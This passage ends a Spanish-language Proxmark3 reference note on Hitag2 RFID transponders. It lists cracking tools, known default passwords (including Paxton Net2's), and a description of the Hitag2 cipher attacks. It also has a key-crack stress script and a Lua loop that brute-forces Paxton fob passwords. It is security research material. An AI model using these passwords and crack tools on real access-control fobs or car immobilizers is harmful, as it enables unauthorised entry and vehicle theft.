lf cmdread d 80 z 100 o 200 c 11000
```

### 15.3 Fix de Timing para Escritura (PR #1983)

El PR #1983 agrega un delay (sleep) entre la autenticacion y el comando de escritura, y entre el comando de escritura y la confirmacion del tag. Esto resuelve el problema de escrituras incorrectas que resultan en `FFFFFFFF`.

```bash
# Compilar desde el branch del PR para escritura mas fiable
git fetch origin pull/1983/head:hitag-write-fix
git checkout hitag-write-fix
make clean && make
```

### 15.4 Probar Tags Dudosos

```bash
# Probar password FFFFFFFF (valor de escritura fallida)
lf hitag reader --21 -k FFFFFFFF

# Probar passwords parciales
lf hitag reader --21 -k BDF5E856
lf hitag reader --21 -k BDFBE846
```

---

## 16. Referencias y Recursos

### 16.1 Documentacion

| Recurso | URL |
|---------|-----|
| Documentos Hitag (PM3) | `http://www.proxmark.org/files/Documents/125%20kHz%20-%20Hitag/` |
| Datasheet Hitag2 Protocol | `http://www.proxmark.org/files/Documents/125%20kHz%20-%20Hitag/HT2protocol.pdf` |
| Datasheet Hitag Micro | `https://www.nxp.com/docs/en/data-sheet/HTMS1X01_8X01.pdf` |
| Datasheet PCF7936 | Disponible en la comunidad |
| Datasheet PCF7946 | Disponible en la comunidad (sensitive) |
| Datasheet generico Hitag | `https://datasheet.datasheetarchive.com/originals/library/Datasheets-IS84/DSAH00483433.pdf` |
| Hitag1 Protocol | `http://www.proxmark.org/files/Documents/125%20kHz%20-%20Hitag/HT1protocol.pdf` |

### 16.2 Herramientas

| Herramienta | Ubicacion / URL |
|-------------|-----------------|
| ht2crack5 | `/tools/hitag2crack/crack5/` |
| ht2crack5opencl | `/tools/hitag2crack/crack5opencl/` |
| ht2crack5gpu | `/tools/hitag2crack/crack5gpu/` (legacy, reemplazado por crack5opencl) |
| ht2crack2 | `/tools/hitag2crack/crack2/` |
| ht2crack3 | `/tools/hitag2crack/crack3/` |
| RFIDler | `https://github.com/AdamLaurie/RFIDler` |
| RFIDler Hitag code | `https://github.com/AdamLaurie/RFIDler/tree/master/hitag2crack` |
| Xhorse Super Chip | `https://www.xhorse.co.uk/wholesale/vvdi-super-chip-transponder-work-with-vvdi2-key.html` |
| Calculadora Paxton | `https://static.badcfe.org/paxton-covert` |
| Sigrok Paxton decoder | `https://github.com/en4rab/sigrok-paxton-pd` |
| Open Source Hitag2 programmer | `https://hackaday.com/2023/10/28/open-source-key-programmer-for-hitag2-keys/` |

### 16.3 Charlas y Videos

| Charla | URL |
|--------|-----|
| Cracking Hitag2 Crypto - Kev Sheldrake (44con) | `https://www.youtube.com/watch?v=abx1hQDCKyg` |
| LF Sniffing videos (Patreon) | Videos sobre lf sniffing y data plot |
| Nat@badcfe - LF Timing & Hitag | `https://www.youtube.com/watch?v=3GWEgmtBw6s` |
| Nat@badcfe - LF Antenna | `https://www.youtube.com/watch?v=bN5Wp8FyG2M` |

### 16.4 Papers Academicos

| Paper | Referencia |
|-------|------------|
| Gone in 360 Seconds | Garcia et al. - Paper original sobre vulnerabilidades Hitag2 |
| Exploits With Scratch | Kev Sheldrake - PoC \|\| GTFO |

### 16.5 Diccionarios de Passwords

| Archivo | Ubicacion |
|---------|-----------|
| ht2_default.dic | `client/dictionaries/ht2_default.dic` |
| Passwords extras | `client/dictionaries/extras/` |

### 16.6 Datos de Paxton

| Recurso | URL |
|---------|-----|
| Dumps de tarjetas Paxton | `https://www.en4rab.co.uk/paxton/paxton-fobs.txt` |
| Calculadora Paxton (gist) | `https://gist.github.com/natmchugh/e8f08350a606dc68bbffbc0f6c44017b` |
| Conversor HTML | `https://htmlpreview.github.io/?https://gist.githubusercontent.com/natmchugh/e8f08350a606dc68bbffbc0f6c44017b/raw/paxton-covert.html` |
| Codigo TWN4 PaxtonDump | Disponible como referencia adjunta |
| Vulnerabilidad RCE | `https://labs.withsecure.com/advisories/paxton-net2-rce` |

### 16.7 Passwords Conocidos

| Sistema | Password (hex) | Password (ASCII) | Modo |
|---------|----------------|-------------------|------|
| Transporte (default fabrica) | `4D494B52` | "MIKR" | Password |
| Paxton Net2 | `BDF5E846` | - | Password |
| Crypto default | `4F4E4D494B52` | "ONMIKR" | Crypto |

> [!info] Procedencia de los passwords
> Todos los valores anteriores (`4D494B52`/"MIKR", `BDF5E846`, `4F4E4D494B52`/"ONMIKR") son passwords públicos/default documentados en datasheets, repositorios y diccionarios públicos del ecosistema Proxmark3; no son secretos privados.

### 16.8 Passwords Automotrices

Los passwords de transponders automotrices son tipicamente unicos por vehiculo. Herramientas como Xhorse Key Tool tienen acceso a un servicio de calculo online que deriva el password a partir del UID del chip.

Ejemplo reportado:
- **Nissan 2009 Altima:** Password crypto = `[redactado]` (obtenido via Xhorse Key Tool)

---

## Apéndice A: Hitag2 y el Cifrado

### A.1 Descripcion del Cifrado

Hitag2 usa un stream cipher basado en LFSR (Linear Feedback Shift Register) de 48 bits. El flujo es:

1. Inicializar LFSR con UID + clave de 48 bits
2. Push del nonce encriptado (nR) a traves del LFSR
3. El nonce se desencripta al pasar
4. Permite desencriptar el valor de challenge (aR)
5. El tag envia pagina 3 (password) encriptada
6. El reader verifica y a partir de ahi toda comunicacion es encriptada

### A.2 Ataques Criptograficos

- **Crack 5 (SAT solver):** El mas rapido. Resuelve el key space de 48 bits usando tecnicas de SAT solving optimizadas para GPU.
- **Crack 2 (Time/Memory tradeoff):** Mas interesante academicamente. Muestra como aplicar tradeoffs a sistemas criptograficos similares.
- **Crack 1 (Online nonce replay):** Ataque online contra el tag fisico usando RFIDler. No implementado en PM3.

> [!info] Autor original de los cracks
> Los cracks originales de Hitag2 fueron implementados por un autor que no quiere su nombre asociado. La version OpenCL optimizada fue implementada por la comunidad. rtfcode (Kev Sheldrake) implemento los cracks para RFIDler.

---

## Apéndice B: Historial de Desarrollo crack5opencl

### B.1 Timeline

| Fecha | Evento |
|-------|--------|
| 2021-01-01 | Se anuncian mejoras GPU de hasta 50% en hitag2crack5 |
| 2021-01-02 | Soporte para CPU via OpenCL, Apple M1, multi-device |
| 2021-01-03 | Multi-GPU benchmark: 4x RTX 3090 en ~7 segundos |
| 2021-01-06 | Primera ejecucion exitosa en Jetson Nano via POCL |
| 2021-01-08 | Soporte Apple M1 GPU |
| 2021-01-13 | PR #1165 mergeado al \x00REPO\x00 |
| 2021-01-14 | Fix default device type (GPU en vez de all) |

### B.2 Evolucion de Versiones

1. `ht2crack5gpu` - Version original GPU NVIDIA
2. `ht2crack5gpu_fast` - Version optimizada con `lop3.b32`
3. `ht2crack5opencl` - Version final multi-plataforma (CPU, GPU, multi-device)

> [!tip] Version recomendada
> Siempre usar `ht2crack5opencl`. Las versiones `crack5gpu` y `crack5gpu_fast` son legacy.

---

## Apéndice C: Scripts Utiles

### C.1 Stress Test (de comunidad)

```bash
for a in $(seq 0 64); do
 key=$(openssl rand -hex 6 | tr a-z A-Z)
 uid=$(openssl rand -hex 4)
 nR=$(../hitag2_gen_nRaR.py ${key} ${uid} 2 | xargs)
 echo "[$i] UID: ${uid}, nR ${nR}, crack5opencl"
 fail=0
 for p in $(seq 0 10); do
 ./ht2crack5opencl ${uid} ${nR} ${p}
 ret=$?
 echo -e "[$i] Expected key was: ${key}\n"
 if [ $ret -ne 0 ]; then
 echo "Error, no key was found."
 fail=1
 break 2
 fi
 done
done
```

### C.2 Brute Force Paxton Password (Lua)

```lua
command = 'lf hitag reader --21 -k %08X'
msg('Bruteforcing Paxton Passwords\n\nStart value: '..start_id..'\nStop value : '..end_id..'\nDelay between tests: '..timeout..' ms')
for hexvalue = start_id, end_id, -1 do
 if core.kbd_enter_pressed() then
 print("aborted by user")
 break
 end
 -- ejecutar comando con hexvalue
end
```

### C.3 Generar claves de prueba

```bash
# Generar nR/aR a partir de clave conocida
./hitag2_gen_nRaR.py <key> <uid> 2
```

---

## Apéndice D: Crosslinks

- [[Proxmark3]] - Herramienta principal
- [[LF RFID]] - Tecnologias de baja frecuencia
- [[NXP Chips]] - Fabricante de chips Hitag
- [[Paxton Net2]] - Sistema de control de acceso
- [[Automotive Immobilizers]] - Inmobilizadores vehiculares
- [[OpenCL]] - Computacion en GPU para cracking
- [[RFIDler]] - Herramienta alternativa para LF
- [[T5577]] - Tags emuladores LF (para downgrade attacks)
- [[EM410x]] - Protocolo LF para downgrade Paxton
- [[Crypto Attacks]] - Ataques criptograficos generales